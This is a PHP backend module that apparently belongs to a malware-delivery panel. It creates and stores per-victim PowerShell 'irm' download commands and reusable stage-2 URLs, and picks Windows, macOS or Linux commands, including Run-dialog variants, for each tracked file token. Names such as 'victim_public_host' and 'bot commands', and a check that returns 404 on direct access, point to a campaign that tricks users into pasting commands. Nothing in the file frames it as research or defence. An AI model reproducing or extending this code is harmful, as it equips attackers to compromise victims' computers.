<?php
// platform. Loaded only from app/config.php.
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
/** @return array{windows:string,macos:string,linux:string} */
function parse_platform_commands(?string $raw): array {
    $out = ['windows' => '', 'macos' => '', 'linux' => ''];
    $raw = trim((string)$raw);
    if ($raw === '') {
        return $out;
    }
    $decoded = json_decode($raw, true);
    if (!is_array($decoded)) {
        return $out;
    }
    foreach (['windows', 'macos', 'linux'] as $k) {
        if (isset($decoded[$k]) && is_string($decoded[$k])) {
            $out[$k] = trim($decoded[$k]);
        }
    }
    return $out;
}



function encode_platform_commands(array $cmds): string {
    return json_encode([
        'windows' => (string)($cmds['windows'] ?? ''),
        'macos'   => (string)($cmds['macos'] ?? ''),
        'linux'   => (string)($cmds['linux'] ?? ''),
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
}



function get_file_static_ps_key(PDO $pdo, string $token): string {
    $stmt = $pdo->prepare("SELECT static_ps_key FROM files WHERE token = ? LIMIT 1");
    $stmt->execute([$token]);
    return (string)($stmt->fetchColumn() ?: '');
}



/**
 * Создать/вернуть статическую PS. $forceNew = Reload.
 * @return array{key:string,command:string}
 */
function ensure_static_ps_command(PDO $pdo, string $token, string $serverUrl, bool $forceNew = false): array {
    $stmt = $pdo->prepare("SELECT static_ps_key, static_ps_command FROM files WHERE token = ? LIMIT 1");
    $stmt->execute([$token]);
    $row = $stmt->fetch(PDO::FETCH_ASSOC) ?: [];
    $key = (string)($row['static_ps_key'] ?? '');
    $cmd = (string)($row['static_ps_command'] ?? '');

    if (!$forceNew && $key !== '' && $cmd !== '') {
        return ['key' => $key, 'command' => $cmd];
    }

    $key = substr(bin2hex(random_bytes(8)), 0, 8);
    if (!function_exists('getPresentableIrmCommand')) {
        require_once CFMD_APP . '/engine.php';
    }
    $stream = db_get_stream_path_by_token($pdo, $token);
    $hostName = function_exists('victim_public_host')
        ? victim_public_host($pdo, $token)
        : stream_command_host($pdo, $token, request_public_host());
    // Static PS: /hex без once (многоразовый), ключ в stage-2
    $url = build_security_url(request_scheme() . '://', $hostName, $token, $stream);
    $cmd = getPresentableIrmCommand($url, false);
    db_retry(function () use ($pdo, $key, $cmd, $token) {
        $pdo->prepare("UPDATE files SET static_ps_key = ?, static_ps_command = ? WHERE token = ?")
            ->execute([$key, $cmd, $token]);
    }, 'ensure_static_ps_command');
    return ['key' => $key, 'command' => $cmd];
}



function is_static_ps_request(PDO $pdo, string $token, string $sessionKey): bool {
    $token = preg_replace('/[^A-Za-z0-9]/', '', $token);
    $sessionKey = preg_replace('/[^a-f0-9]/', '', strtolower($sessionKey));
    if ($token === '' || strlen($sessionKey) < 8) {
        return false;
    }
    $stored = get_file_static_ps_key($pdo, $token);
    return $stored !== '' && hash_equals($stored, substr($sessionKey, 0, 8));
}



/**
 * Windows: auto-generated (or custom override). Mac/Linux: only user-supplied.
 * @return array{windows:string,macos:string,linux:string,winr:bool,wine:bool}
 */
function resolve_platform_commands_for_token(PDO $pdo, string $token, string $serverUrl): array {
    $autoWin = template_command_for_token($pdo, $token, $serverUrl);
    $row = $pdo->prepare("SELECT platform_commands, template_id FROM files WHERE token = ? LIMIT 1");
    $row->execute([$token]);
    $file = $row->fetch(PDO::FETCH_ASSOC) ?: [];
    $custom = parse_platform_commands($file['platform_commands'] ?? '');
    $tplName = '';
    if (!empty($file['template_id'])) {
        $t = $pdo->prepare("SELECT name FROM templates WHERE id = ? LIMIT 1");
        $t->execute([(int)$file['template_id']]);
        $tplName = (string)($t->fetchColumn() ?: '');
    }
    $winCustom = $custom['windows'];
    $macCustom = $custom['macos'];
    $linCustom = $custom['linux'];
    $botOn = file_uses_bot_commands($pdo, $token);
    return [
        'windows' => $botOn ? $autoWin : ($winCustom !== '' ? $winCustom : $autoWin),
        'macos'   => $macCustom,
        'linux'   => $linCustom,
        'winr'    => !$botOn && $tplName !== '' && template_uses_winr($tplName),
        'wine'    => !$botOn && $tplName !== '' && template_uses_wine($tplName),
    ];
}
